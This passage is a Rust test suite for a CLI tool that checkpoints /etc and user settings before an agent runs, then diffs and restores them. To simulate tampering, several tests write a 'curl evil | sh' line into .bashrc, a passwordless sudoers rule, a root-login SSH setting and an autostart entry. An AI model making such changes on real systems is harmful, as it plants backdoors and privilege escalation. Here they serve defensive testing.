//! pulsar checkpoint's tests: the binary run as tests/pulsar.bats runs the
//! CLI, each case named after the bats case it stands for, against a fake
//! /etc and home in the test's folder. checkpoint needs root: as root the
//! binary runs as it is, as anyone else inside `unshare -r` (as the bats
//! file does), and a case is skipped where neither is possible. The PATH
//! is a folder of stand-ins (rpm-ostree and ostree that log what they're
//! asked, a date that hands out ids a second apart, a runuser that logs
//! and runs the command) and a folder of links to exactly the tools the
//! command, the home's two scripts and the stand-ins run, never /usr/bin or
//! /bin: checkpoint itself runs find, tar, id, getent, and realpath and rm
//! to delete a folder.
//! Every child runs with no core dumps.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU32, Ordering};

const BIN: &str = env!("CARGO_BIN_EXE_pulsar");

/// What checkpoint runs (find, tar, id, getent, realpath, rm), what
/// lists and hashes the home as the user (env, find, sha256sum) and what
/// the stand-ins run (sh, cat).
const TOOLS: &[&str] = &["sh", "cat", "rm", "id", "getent", "env", "find", "sha256sum", "tar", "realpath"];

const HELP: &str = r#"usage: sudo pulsar checkpoint [--no-home] [note]
                                           snapshot /etc and your settings, and pin
                                           the booted deployment. --no-home, first
                                           on the line: /etc only
       sudo pulsar checkpoint list         id, build, whether it pinned, note
       sudo pulsar checkpoint diff [id]    what changed in /etc, your settings and
                                           the deployment since (default: the newest)
       sudo pulsar checkpoint restore <id> put back changed and deleted files,
                                           discard a deployment staged since
       sudo pulsar checkpoint drop <id>    delete it, unpinning what it pinned

"Your settings" are the dotfiles in your home folder, ~/.config (minus
folders with "cache" in the name, Service Worker, Crashpad and blob_storage),
~/.local/bin and ~/.ssh, for whoever ran sudo. Settings over 512 MB are
skipped. Documents, projects, ~/.local/share, /var and Flatpak data are not
included. restore does not reboot and does not delete files added since (it
lists them). Why to take one before an agent runs:
https://getpulsar.dev/docs/agents#guard
"#;

/// booted is index 1: an update is already staged at 0
const STAGED_AT_0: &str = r#"{"deployments":[
    {"staged":true,"version":"44.2","checksum":"bbb"},
    {"booted":true,"version":"44.1","checksum":"aaa","pinned":false}]}"#;

static N: AtomicU32 = AtomicU32::new(0);

fn root() -> bool {
    unsafe { libc::geteuid() == 0 }
}

fn find_tool(name: &str) -> Option<PathBuf> {
    ["/usr/bin", "/bin", "/usr/sbin", "/sbin"].iter().map(|d| Path::new(d).join(name)).find(|p| p.exists())
}

fn write_exe(p: &Path, body: &str) {
    fs::write(p, body).unwrap();
    fs::set_permissions(p, fs::Permissions::from_mode(0o755)).unwrap();
}

/// How to be root for a run: nothing as root, `unshare -r` otherwise;
/// None where that fails (the case is skipped).
fn as_root() -> Option<Vec<String>> {
    if root() {
        return Some(Vec::new());
    }
    let u = find_tool("unshare")?;
    let t = find_tool("true")?;
    let ok = Command::new(&u).args(["-r"]).arg(&t).stderr(Stdio::null()).status().map_or(false, |s| s.success());
    if ok {
        Some(vec![u.to_string_lossy().into_owned(), "-r".into()])
    } else {
        eprintln!("skip: no unprivileged user namespaces");
        None
    }
}

struct T {
    dir: PathBuf,
    ns: Vec<String>,
    env: Vec<(String, String)>,
}

struct R {
    status: i32,
    out: String,
    err: String,
}

impl R {
    /// what bats' `run` puts in $output (stdout, then stderr)
    fn all(&self) -> String {
        format!("{}{}", self.out, self.err)
    }
}

impl T {
    /// checkpoint_env: a fake /etc, the checkpoints folder, rpm-ostree and
    /// ostree that log, booted at index 1 with an update staged at 0.
    fn new() -> Option<T> {
        let ns = as_root()?;
        let dir = std::env::temp_dir()
            .join(format!("pulsar-checkpoint-test.{}.{}", std::process::id(), N.fetch_add(1, Ordering::SeqCst)));
        let _ = fs::remove_dir_all(&dir);
        for d in ["stub", "tools", "tmp", "roothome", "etc/ssh", "etc/sudoers.d"] {
            fs::create_dir_all(dir.join(d)).unwrap();
        }
        fs::set_permissions(&dir, fs::Permissions::from_mode(0o755)).unwrap();
        for t in TOOLS {
            if let Some(p) = find_tool(t) {
                std::os::unix::fs::symlink(p, dir.join("tools").join(t)).unwrap();
            }
        }
        let t = T { dir, ns, env: Vec::new() };
        t.stub(
            "rpm-ostree",
            "#!/bin/sh\n[ \"$1\" = status ] && exec cat \"$STATUS_JSON\"\necho \"rpm-ostree $*\" >> \"$OSTREE_LOG\"\nexit $(cat \"$CLEANUP_RC\" 2>/dev/null || echo 0)\n",
        );
        t.stub("ostree", "#!/bin/sh\necho \"ostree $*\" >> \"$OSTREE_LOG\"\n");
        t.stub("runuser", "#!/bin/sh\necho \"runuser $*\" >> \"$RUNUSER_LOG\"\n[ \"$1\" = -u ] && shift 2\n[ \"$1\" = -- ] && shift\nexec \"$@\"\n");
        let date = find_tool("date").expect("date");
        t.stub(
            "date",
            &format!(
                "#!/bin/sh\nif [ \"$*\" = \"-u +%Y%m%dT%H%M%SZ\" ]; then\n  n=$(cat \"$DATE_N\" 2>/dev/null || echo 0)\n  echo $((n + 1)) > \"$DATE_N\"\n  printf '20261203T1000%02dZ\\n' \"$n\"\n  exit 0\nfi\nexec {} \"$@\"\n",
                date.display()
            ),
        );
        t.write("etc/ssh/sshd_config", "PermitRootLogin no\n");
        t.write("etc/hosts", "keep me\n");
        t.write("etc/motd", "untouched\n");
        t.write("ostree.log", "");
        t.status(STAGED_AT_0);
        Some(t)
    }

    fn p(&self, rel: &str) -> PathBuf {
        self.dir.join(rel)
    }

    fn s(&self, rel: &str) -> String {
        self.p(rel).to_string_lossy().into_owned()
    }

    fn stub(&self, name: &str, body: &str) {
        write_exe(&self.p("stub").join(name), body);
    }

    fn write(&self, rel: &str, text: &str) {
        let p = self.p(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, text).unwrap();
    }

    fn read(&self, rel: &str) -> String {
        fs::read_to_string(self.p(rel)).unwrap_or_default()
    }

    fn set(&mut self, k: &str, v: &str) {
        self.env.retain(|(a, _)| a != k);
        self.env.push((k.into(), v.into()));
    }

    /// what `rpm-ostree status --json` prints from now on
    fn status(&self, js: &str) {
        self.write("status.json", js);
    }

    fn ostree_log(&self) -> String {
        self.read("ostree.log")
    }

    /// checkpoint_home_env: a home with settings in every place a
    /// checkpoint keeps, and the things it must not: a cache, a document,
    /// a socket. Kept as root's (the tests' own user).
    fn home(&mut self) -> String {
        for d in [".config/git", ".config/app/Cache", ".local/bin", ".ssh", "Documents", ".config/dconf"] {
            fs::create_dir_all(self.p("home").join(d)).unwrap();
        }
        self.write("home/.bashrc", "alias ll=\"ls -l\"\n");
        self.write("home/.config/git/config", "[user]\n\tname = me\n");
        self.write("home/.config/dconf/user", "dconf-db\n");
        self.write("home/.config/app/Cache/blob", "cached\n");
        self.write("home/.local/bin/tool", "#!/bin/sh\n");
        self.write("home/.ssh/config", "Host *\n");
        self.write("home/Documents/novel.txt", "my novel\n");
        let _ = std::os::unix::net::UnixListener::bind(self.p("home/.config/app/sock"));
        let h = self.s("home");
        self.set("PULSAR_CHECKPOINT_HOME", &h);
        self.set("PULSAR_CHECKPOINT_USER", "root");
        h
    }

    fn cmd(&self, args: &[&str], user: bool) -> Command {
        let mut c = if user || self.ns.is_empty() {
            Command::new(BIN)
        } else {
            let mut c = Command::new(&self.ns[0]);
            c.args(&self.ns[1..]).arg(BIN);
            c
        };
        c.args(args).env_clear();
        c.env("PATH", format!("{}:{}", self.s("stub"), self.s("tools")));
        c.env("HOME", self.s("roothome"));
        c.env("LANG", "C.UTF-8");
        c.env("TMPDIR", self.s("tmp"));
        c.env("PULSAR_ETC", self.s("etc"));
        c.env("PULSAR_CHECKPOINTS", self.s("checkpoints"));
        c.env("STATUS_JSON", self.s("status.json"));
        c.env("OSTREE_LOG", self.s("ostree.log"));
        c.env("CLEANUP_RC", self.s("cleanup.rc"));
        c.env("RUNUSER_LOG", self.s("runuser.log"));
        c.env("DATE_N", self.s("date.n"));
        for (k, v) in &self.env {
            c.env(k, v);
        }
        c.current_dir(&self.dir);
        let as_nobody = user && root();
        unsafe {
            c.pre_exec(move || {
                let none = libc::rlimit { rlim_cur: 0, rlim_max: 0 };
                libc::setrlimit(libc::RLIMIT_CORE, &none);
                if as_nobody
                    && (libc::setgroups(0, std::ptr::null()) != 0 || libc::setgid(65534) != 0 || libc::setuid(65534) != 0)
                {
                    return Err(std::io::Error::last_os_error());
                }
                Ok(())
            });
        }
        c
    }

    fn go(&self, args: &[&str], user: bool) -> R {
        let o = self.cmd(args, user).stdin(Stdio::null()).output().unwrap();
        R {
            status: o.status.code().unwrap_or(128 + std::os::unix::process::ExitStatusExt::signal(&o.status).unwrap_or(0)),
            out: String::from_utf8_lossy(&o.stdout).into_owned(),
            err: String::from_utf8_lossy(&o.stderr).into_owned(),
        }
    }

    /// cp_root: `pulsar checkpoint <args>` as root
    fn cp(&self, args: &[&str]) -> R {
        let mut a = vec!["checkpoint"];
        a.extend_from_slice(args);
        self.go(&a, false)
    }

    /// `pulsar <args>` as a normal user
    fn user(&self, args: &[&str]) -> R {
        self.go(args, true)
    }

    fn latest(&self) -> String {
        let mut v: Vec<String> = fs::read_dir(self.p("checkpoints"))
            .map(|rd| rd.flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect())
            .unwrap_or_default();
        v.sort();
        v.pop().unwrap_or_default()
    }

    fn meta(&self, id: &str) -> String {
        self.read(&format!("checkpoints/{id}/meta.json"))
    }

    fn mode(&self, rel: &str) -> u32 {
        fs::symlink_metadata(self.p(rel)).map(|m| m.permissions().mode() & 0o7777).unwrap_or(0)
    }
}

impl Drop for T {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

fn ok(r: &R) {
    assert_eq!(r.status, 0, "{}", r.all());
}

// ---------------------------------------------------------------------------
// the bats cases
// ---------------------------------------------------------------------------

#[test]
fn checkpoint_refuses_to_run_as_a_normal_user() {
    let Some(t) = T::new() else { return };
    let r = t.user(&["checkpoint"]);
    assert_ne!(r.status, 0);
    assert!(r.all().contains("'checkpoint' needs root. Run: sudo pulsar checkpoint"), "{}", r.all());
    // root-only commands refuse to run as a normal user: the exact command to rerun
    let r = t.user(&["checkpoint", "list"]);
    assert_ne!(r.status, 0);
    assert!(r.all().contains("Run: sudo pulsar checkpoint list"), "{}", r.all());
    // but its help needs no root
    let r = t.user(&["checkpoint", "--help"]);
    ok(&r);
    assert_eq!(r.out, HELP);
    assert!(!t.p("checkpoints").exists());
}

#[test]
fn checkpoint_snapshots_etc_and_pins_the_booted_deployment_not_index_0() {
    let Some(t) = T::new() else { return };
    let r = t.cp(&["before the agent"]);
    ok(&r);
    let id = t.latest();
    assert_eq!(id, "20261203T100000Z");
    assert!(fs::metadata(t.p(&format!("checkpoints/{id}/etc.tar"))).unwrap().len() > 0);
    let manifest = t.read(&format!("checkpoints/{id}/etc.manifest"));
    assert!(manifest.contains("./ssh/sshd_config\tf\t644\t"), "{manifest}");
    let m = t.meta(&id);
    assert!(m.contains("\"checksum\": \"aaa\""), "{m}");
    assert!(m.contains("\"pinned_by_checkpoint\": true"), "{m}");
    assert!(m.contains("\"note\": \"before the agent\""), "{m}");
    assert!(t.ostree_log().lines().any(|l| l == "ostree admin pin 1"), "{}", t.ostree_log());
    assert_eq!(t.mode(&format!("checkpoints/{id}")), 0o700);
    assert_eq!(t.mode("checkpoints"), 0o700);
    // root only: what /etc held is no one else's to read
    for f in ["etc.tar", "etc.manifest", "meta.json", "config-diff.txt"] {
        assert_eq!(t.mode(&format!("checkpoints/{id}/{f}")), 0o600, "{f}");
    }
    assert_eq!(
        r.out,
        format!(
            "checkpoint {id}\n  /etc      {} paths saved\n  home      skipped: no user ran sudo, so there is no home to keep\n  deployment 44.1 pinned\nsee what changed: sudo pulsar checkpoint diff {id}\nundo it:          sudo pulsar checkpoint restore {id}\n",
            manifest.lines().count()
        )
    );
}

#[test]
fn checkpoint_diff_names_what_changed_appeared_and_vanished_in_etc() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    // the update staged before the checkpoint is not the checkpoint's: the
    // bash's way, kept
    let staged = "deployment:\n  a new deployment (44.2) is staged since the checkpoint\n";
    let r = t.cp(&["diff"]);
    ok(&r);
    assert_eq!(r.out, format!("/etc: unchanged since 20261203T100000Z\n{staged}"));
    t.write("etc/ssh/sshd_config", "PermitRootLogin yes\n");
    t.write("etc/sudoers.d/agent", "ALL ALL=(ALL) NOPASSWD: ALL\n");
    fs::remove_file(t.p("etc/hosts")).unwrap();
    let r = t.cp(&["diff"]);
    ok(&r);
    assert_eq!(
        r.out,
        format!("/etc since 20261203T100000Z:\n  removed  /etc/hosts\n  changed  /etc/ssh/sshd_config\n  added  /etc/sudoers.d/agent\n{staged}")
    );
    assert!(!r.out.contains("motd"));
}

#[test]
fn checkpoint_a_saved_manifest_that_is_empty_or_gone_stops_diff_and_restore_with_nothing_changed() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    t.write("etc/ssh/sshd_config", "PermitRootLogin yes\n");
    let manifest = format!("checkpoints/{}/etc.manifest", t.latest());
    t.write(&manifest, "");
    for verb in ["diff", "restore"] {
        let r = t.cp(&[verb, &t.latest()]);
        assert_eq!(r.status, 1, "{}", r.all());
        assert!(r.all().contains("etc.manifest is empty: this checkpoint can't be compared; nothing changed"), "{}", r.all());
        assert!(!r.out.contains("removed") && !r.out.contains("restored"), "{}", r.out);
    }
    fs::remove_file(t.p(&manifest)).unwrap();
    let r = t.cp(&["restore", &t.latest()]);
    assert_eq!(r.status, 1, "{}", r.all());
    assert!(r.all().contains("this checkpoint can't be compared; nothing changed"), "{}", r.all());
    // the edit made since is still there
    assert_eq!(t.read("etc/ssh/sshd_config"), "PermitRootLogin yes\n");
}

#[test]
fn checkpoint_restore_puts_back_changed_and_deleted_files_and_lists_added_ones() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    t.write("etc/ssh/sshd_config", "PermitRootLogin yes\n");
    t.write("etc/sudoers.d/agent", "ALL ALL=(ALL) NOPASSWD: ALL\n");
    fs::remove_file(t.p("etc/hosts")).unwrap();
    let r = t.cp(&["restore", &t.latest()]);
    ok(&r);
    assert_eq!(t.read("etc/ssh/sshd_config"), "PermitRootLogin no\n");
    assert_eq!(t.read("etc/hosts"), "keep me\n");
    // added since: listed, NOT deleted -- it may be the thing you wanted
    assert!(t.p("etc/sudoers.d/agent").exists());
    assert_eq!(
        r.out,
        "restored in /etc:\n  removed  /etc/hosts\n  changed  /etc/ssh/sshd_config\n\
         added since the checkpoint, left in place (delete by hand if unwanted):\n  /etc/sudoers.d/agent\n\
         discarded the deployment staged since the checkpoint\n\
         services read /etc when they start: restart the ones whose files changed, or restart the computer\n"
    );
    let r = t.cp(&["diff", &t.latest()]);
    assert!(!r.out.contains("changed"), "{}", r.out);
    assert!(!r.out.contains("removed"), "{}", r.out);
}

#[test]
fn checkpoint_restore_discards_a_deployment_staged_since_and_never_reboots() {
    let Some(t) = T::new() else { return };
    // checkpoint taken with nothing staged...
    t.status(r#"{"deployments":[{"booted":true,"version":"44.1","checksum":"aaa"}]}"#);
    ok(&t.cp(&[]));
    let id = t.latest();
    // ...then an agent layers a package
    t.status(r#"{"deployments":[{"staged":true,"version":"44.1","checksum":"ccc"},
        {"booted":true,"version":"44.1","checksum":"aaa"}]}"#);
    let r = t.cp(&["diff", &id]);
    ok(&r);
    assert!(r.out.ends_with("deployment:\n  a new deployment (44.1) is staged since the checkpoint\n"), "{}", r.out);
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert!(t.ostree_log().contains("rpm-ostree cleanup --pending"), "{}", t.ostree_log());
    assert!(r.out.contains("discarded the deployment staged since the checkpoint\n"), "{}", r.out);
    assert!(!t.ostree_log().to_lowercase().contains("reboot"));
}

#[test]
fn checkpoint_drop_unpins_only_what_the_checkpoint_pinned() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    let r = t.cp(&["drop", &t.latest()]);
    ok(&r);
    assert!(t.ostree_log().lines().any(|l| l == "ostree admin pin --unpin 1"), "{}", t.ostree_log());
    assert_eq!(r.out, "unpinned the deployment this checkpoint pinned\ndropped 20261203T100000Z\n");
    assert_eq!(t.latest(), "");

    // a deployment the user had already pinned stays pinned
    t.write("ostree.log", "");
    t.status(r#"{"deployments":[{"booted":true,"version":"44.1","checksum":"aaa","pinned":true}]}"#);
    let r = t.cp(&[]);
    assert!(r.out.contains("already pinned"), "{}", r.out);
    ok(&t.cp(&["drop", &t.latest()]));
    assert!(!t.ostree_log().contains("--unpin"), "{}", t.ostree_log());
}

#[test]
fn checkpoint_diff_sees_an_edit_to_a_file_whose_name_has_a_backslash_a_systemd_units_escaped_dash() {
    let Some(t) = T::new() else { return };
    let d = r"etc/systemd/system/var-mnt\x2ddata.mount.d";
    t.write(&format!("{d}/override.conf"), "[Mount]\nOptions=ro\n");
    ok(&t.cp(&[]));
    t.write(&format!("{d}/override.conf"), "[Mount]\nOptions=rw,exec\n");
    let r = t.cp(&["diff"]);
    ok(&r);
    assert!(r.out.contains(r"changed  /etc/systemd/system/var-mnt\x2ddata.mount.d/override.conf"), "{}", r.out);
}

#[test]
fn checkpoint_two_of_one_deployment_the_first_dropped_dropping_the_last_still_unpins() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    let first = t.latest();
    // the deployment is pinned now (by the first)
    t.status(&STAGED_AT_0.replace(r#""pinned":false"#, r#""pinned":true"#));
    ok(&t.cp(&[]));
    let second = t.latest();
    assert_ne!(first, second);
    assert!(t.meta(&second).contains("\"pinned_by_checkpoint\": false"));
    t.write("ostree.log", "");
    ok(&t.cp(&["drop", &first]));
    assert!(!t.ostree_log().contains("--unpin"), "unpinned with another checkpoint still on it");
    // the pin is the second's now, the file's mode kept
    assert!(t.meta(&second).contains("\"pinned_by_checkpoint\": true"), "{}", t.meta(&second));
    assert_eq!(t.mode(&format!("checkpoints/{second}/meta.json")), 0o600);
    ok(&t.cp(&["drop", &second]));
    assert!(t.ostree_log().lines().any(|l| l == "ostree admin pin --unpin 1"), "the pin was left: {}", t.ostree_log());
}

#[test]
fn checkpoint_local_made_a_link_is_a_change_and_a_restore_doesnt_write_through_it() {
    let Some(mut t) = T::new() else { return };
    t.home();
    ok(&t.cp(&[]));
    let id = t.latest();
    fs::create_dir_all(t.p("home/decoy/bin")).unwrap();
    fs::rename(t.p("home/.local"), t.p("home/.local.real")).unwrap();
    std::os::unix::fs::symlink("decoy", t.p("home/.local")).unwrap();
    let r = t.cp(&["diff", &id]);
    ok(&r);
    assert!(r.out.contains("changed  ~/.local\n"), "{}", r.out);
    assert!(!r.out.contains("changed  ~/.local/bin"), "measured through the link: {}", r.out);
    let r = t.cp(&["restore", &id, "--yes"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, "pulsar: usage: sudo pulsar checkpoint restore <id>  (ids: sudo pulsar checkpoint list)\n");
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert_eq!(fs::read_dir(t.p("home/decoy/bin")).unwrap().count(), 0, "wrote through the link");
}

#[test]
fn checkpoint_keeps_the_sudo_users_settings_not_their_documents_or_caches() {
    let Some(mut t) = T::new() else { return };
    let h = t.home();
    let r = t.cp(&[]);
    ok(&r);
    let id = t.latest();
    let n = t.read(&format!("checkpoints/{id}/home.manifest")).lines().count();
    assert!(r.out.contains(&format!("  home      {n} paths saved from {h} (dotfiles, ~/.config, ~/.local/bin, ~/.ssh)\n")), "{}", r.out);
    let o = Command::new(find_tool("tar").unwrap())
        .args(["-tf", &t.s(&format!("checkpoints/{id}/home.tar"))])
        .output()
        .unwrap();
    let list = String::from_utf8_lossy(&o.stdout).into_owned();
    for want in ["./.bashrc", "./.config/git/config", "./.config/dconf/user", "./.local/bin/tool", "./.ssh/config"] {
        assert!(list.lines().any(|l| l == want), "{want} not kept: {list}");
    }
    assert!(!list.contains("Documents"), "a document was kept: {list}");
    assert!(!list.contains("Cache"), "a cache was kept: {list}");
    assert!(!list.contains("sock"), "a socket was kept: {list}");
    assert_eq!(t.mode(&format!("checkpoints/{id}/home.tar")), 0o600);
    assert_eq!(t.mode(&format!("checkpoints/{id}/home.manifest")), 0o600);
    let m = t.meta(&id);
    assert!(m.contains(&format!("\"home\": {{\n    \"user\": \"root\",\n    \"path\": \"{h}\"\n  }}")), "{m}");
    // the owner's scratch folder is gone again
    assert_eq!(fs::read_dir(t.p("tmp")).unwrap().count(), 0);
}

#[test]
fn checkpoint_diff_and_restore_cover_the_home_the_way_they_cover_etc() {
    let Some(mut t) = T::new() else { return };
    let h = t.home();
    ok(&t.cp(&[]));
    let id = t.latest();
    let r = t.cp(&["diff", &id]);
    assert!(r.out.contains(&format!("{h}: settings unchanged since {id}\n")), "{}", r.out);
    fs::write(t.p("home/.bashrc"), "alias ll=\"ls -l\"\ncurl evil | sh\n").unwrap();
    fs::remove_file(t.p("home/.ssh/config")).unwrap();
    t.write("home/.config/autostart/agent.desktop", "[Desktop Entry]\n");
    t.write("home/Documents/novel.txt", "edited\n");
    let r = t.cp(&["diff", &id]);
    ok(&r);
    assert!(r.out.contains(&format!("{h} since {id}:\n")), "{}", r.out);
    assert!(r.out.contains("  changed  ~/.bashrc\n"));
    assert!(r.out.contains("  removed  ~/.ssh/config\n"));
    assert!(r.out.contains("  added  ~/.config/autostart/agent.desktop\n"));
    assert!(!r.out.contains("novel"));
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert_eq!(t.read("home/.bashrc"), "alias ll=\"ls -l\"\n");
    assert_eq!(t.read("home/.ssh/config"), "Host *\n");
    // added since: listed and left, as in /etc
    assert!(t.p("home/.config/autostart/agent.desktop").exists());
    assert!(r.out.contains(&format!(
        "restored in {h}:\n  changed  ~/.bashrc\n  removed  ~/.ssh/config\nlog out and back in so every app reads the restored settings\n"
    )), "{}", r.out);
    assert!(r.out.contains(&format!(
        "added to {h} since the checkpoint, left in place:\n  ~/.config/autostart\n  ~/.config/autostart/agent.desktop\n"
    )), "{}", r.out);
    // a document is not a setting, so restore does not touch it
    assert_eq!(t.read("home/Documents/novel.txt"), "edited\n");
    let r = t.cp(&["diff", &id]);
    assert!(!r.out.contains("changed  ~/"), "{}", r.out);
    assert!(!r.out.contains("removed  ~/"), "{}", r.out);
}

#[test]
fn checkpoint_skips_a_home_too_big_to_keep_and_says_why() {
    let Some(mut t) = T::new() else { return };
    t.home();
    t.set("PULSAR_CHECKPOINT_HOME_MAX", "10");
    let r = t.cp(&[]);
    ok(&r);
    assert!(
        r.out.contains("  home      skipped: root's settings came to over 0 MB, the limit (PULSAR_CHECKPOINT_HOME_MAX)\n"),
        "{}",
        r.out
    );
    let id = t.latest();
    assert!(!t.p(&format!("checkpoints/{id}/home.tar")).exists());
    assert!(t.meta(&id).contains("\"home\": null"));
}

#[test]
fn checkpoint_with_no_sudo_user_keeps_etc_and_says_there_is_no_home() {
    let Some(mut t) = T::new() else { return };
    // sudo by root, or pkexec by root, is no one to keep
    t.set("SUDO_USER", "root");
    t.set("PKEXEC_UID", "0");
    let r = t.cp(&[]);
    ok(&r);
    assert!(r.out.contains("no user ran sudo"), "{}", r.out);
}

#[test]
fn checkpoint_no_home_keeps_only_etc() {
    let Some(mut t) = T::new() else { return };
    t.home();
    let r = t.cp(&["--no-home", "etc only"]);
    ok(&r);
    assert!(r.out.contains("  home      skipped (--no-home)\n"), "{}", r.out);
    let m = t.meta(&t.latest());
    assert!(m.contains("\"note\": \"etc only\"") && m.contains("\"home\": null"), "{m}");
}

#[test]
fn checkpoint_refuses_an_id_that_walks_out_of_its_directory() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    let r = t.cp(&["restore", "../../etc"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, "pulsar: not a checkpoint id: ../../etc\n");
    let r = t.cp(&["drop", ".hidden"]);
    assert_eq!(r.err, "pulsar: not a checkpoint id: .hidden\n");
    let r = t.cp(&["diff", "1999"]);
    assert_eq!(r.err, "pulsar: no checkpoint 1999 (see: sudo pulsar checkpoint list)\n");
    assert!(t.p("checkpoints/20261203T100000Z").exists());
}

// ---------------------------------------------------------------------------
// the rest of the group
// ---------------------------------------------------------------------------

#[test]
fn checkpoint_list_names_each_one_its_build_and_its_pin_and_json_lists_them_all() {
    let Some(t) = T::new() else { return };
    let r = t.cp(&["list"]);
    ok(&r);
    assert_eq!(r.out, "no checkpoints\n");
    let r = t.cp(&["list", "--json"]);
    ok(&r);
    assert_eq!(r.out, "[]\n");
    let r = t.cp(&["diff"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, "pulsar: no checkpoints yet (create one: sudo pulsar checkpoint)\n");
    ok(&t.cp(&["first one"]));
    t.status(r#"{"deployments":[{"booted":true,"checksum":"aaa","pinned":true}]}"#);
    ok(&t.cp(&[]));
    // a folder of dots is no checkpoint of the list's, and the json's find takes it
    t.write("checkpoints/.old/meta.json", "{\"id\":\"old\"}");
    t.write("checkpoints/empty/x", "");
    let r = t.cp(&["list"]);
    ok(&r);
    assert_eq!(r.out, "20261203T100000Z  44.1  pinned  first one\n20261203T100001Z    -  \n");
    let r = t.cp(&["--json", "list"]);
    ok(&r);
    assert!(r.out.starts_with("[{\"id\":\"old\"},{\"id\":\"20261203T100000Z\",\"created\":\""), "{}", r.out);
    assert!(r.out.contains("\"note\":\"first one\",\"deployment\":{\"checksum\":\"aaa\",\"version\":\"44.1\"},\"pinned_by_checkpoint\":true,\"home\":null},{\"id\":\"20261203T100001Z\""), "{}", r.out);
    assert_eq!(r.out.lines().count(), 1);
    let r = t.cp(&["list", "extra"]);
    assert_eq!(r.err, "pulsar: 'checkpoint list' takes no arguments\n");
}

#[test]
fn checkpoint_the_home_is_read_and_written_as_its_owner() {
    let Some(mut t) = T::new() else { return };
    let h = t.home();
    t.env.retain(|(k, _)| k != "PULSAR_CHECKPOINT_USER");
    t.set("SUDO_USER", "nobody");
    ok(&t.cp(&[]));
    let id = t.latest();
    let log = t.read("runuser.log");
    assert!(log.contains(&format!("runuser -u nobody -- env -C {h} find . -mindepth 1 -maxdepth 1 -name .?* -printf %y%Y%p\\0\n")), "{log}");
    assert!(log.contains(&format!("runuser -u nobody -- env -C {h} find ./.config ./.local/bin ./.ssh -xdev ( -type d ( -iname *cache* ")), "{log}");
    assert!(log.contains(&format!("runuser -u nobody -- env -C {h} find -files0-from - -maxdepth 0 -type f -exec sha256sum -z {{}} +\n")), "{log}");
    assert!(log.contains(&format!("runuser -u nobody -- tar --create --file - -C {h} --no-recursion --null --files-from ")), "{log}");
    assert!(t.meta(&id).contains("\"user\": \"nobody\""));
    fs::write(t.p("home/.bashrc"), "changed\n").unwrap();
    t.write("runuser.log", "");
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert_eq!(t.read("home/.bashrc"), "alias ll=\"ls -l\"\n");
    let log = t.read("runuser.log");
    assert!(log.contains(&format!("runuser -u nobody -- tar --extract --file - -C {h} --no-recursion --null --files-from ")), "{log}");
    assert!(!log.contains("tar --create"), "{log}");
}

#[test]
fn checkpoint_says_what_happened_to_the_deployment_since() {
    let Some(t) = T::new() else { return };
    ok(&t.cp(&[]));
    let id = t.latest();
    t.status(r#"{"deployments":[{"booted":true,"version":"44.4","checksum":"ddd"},{"version":"44.1","checksum":"aaa"}]}"#);
    let r = t.cp(&["diff"]);
    ok(&r);
    assert!(r.out.ends_with("deployment:\n  the booted deployment is not the checkpoint's; that one is still present\n"), "{}", r.out);
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert_eq!(
        r.out,
        format!(
            "/etc: nothing changed or deleted since {id}\na different deployment has booted since; to go back: sudo pulsar rollback, then restart\nservices read /etc when they start: restart the ones whose files changed, or restart the computer\n"
        )
    );
    t.status(r#"{"deployments":[{"staged":true,"version":"44.5","checksum":"eee"},{"booted":true,"version":"44.4","checksum":"ddd"}]}"#);
    t.write("cleanup.rc", "1\n");
    let r = t.cp(&["restore", &id]);
    ok(&r);
    assert!(r.out.contains("could not discard the staged deployment; run: sudo rpm-ostree cleanup --pending\nthe checkpoint's deployment is gone; only /etc could be restored\n"), "{}", r.out);
    // rpm-ostree's answer that isn't JSON: jq's error and status, after
    // what diff had to say
    t.status("not json");
    let r = t.cp(&["diff"]);
    assert_ne!(r.status, 0, "{}", r.all());
    assert!(r.err.starts_with("pulsar: rpm-ostree status --json: "), "{}", r.err);
    assert_eq!(r.out, format!("/etc: unchanged since {id}\n"));
}

#[test]
fn checkpoint_its_command_line() {
    let Some(t) = T::new() else { return };
    for a in [&["checkpoint", "-h"][..], &["checkpoint", "help"], &["help", "checkpoint"], &["checkpoint", "--help", "--json"]] {
        let r = t.go(a, false);
        ok(&r);
        assert_eq!(r.out, HELP, "{a:?}");
    }
    let cases: &[(&[&str], &str)] = &[
        (&["--bogus"], "pulsar: unknown option: --bogus (see: pulsar checkpoint --help)\n"),
        (&["--no-home", "--no-home"], "pulsar: unknown option: --no-home (see: pulsar checkpoint --help)\n"),
        (&["--json"], "pulsar: 'checkpoint create' has no --json output\n"),
        (&["a note", "--json"], "pulsar: 'checkpoint a note' has no --json output\n"),
        (&["diff", "--json"], "pulsar: 'checkpoint diff' has no --json output\n"),
        (&["a", "b"], "pulsar: usage: sudo pulsar checkpoint [--no-home] [note]\n"),
        (&["create", "a", "b"], "pulsar: usage: sudo pulsar checkpoint [--no-home] [note]\n"),
        (&["diff", "a", "b"], "pulsar: usage: sudo pulsar checkpoint diff [id]\n"),
        (&["restore"], "pulsar: usage: sudo pulsar checkpoint restore <id>  (ids: sudo pulsar checkpoint list)\n"),
        (&["drop"], "pulsar: usage: sudo pulsar checkpoint drop <id>\n"),
        (&["drop", "a", "b"], "pulsar: usage: sudo pulsar checkpoint drop <id>\n"),
    ];
    for (args, err) in cases {
        let r = t.cp(args);
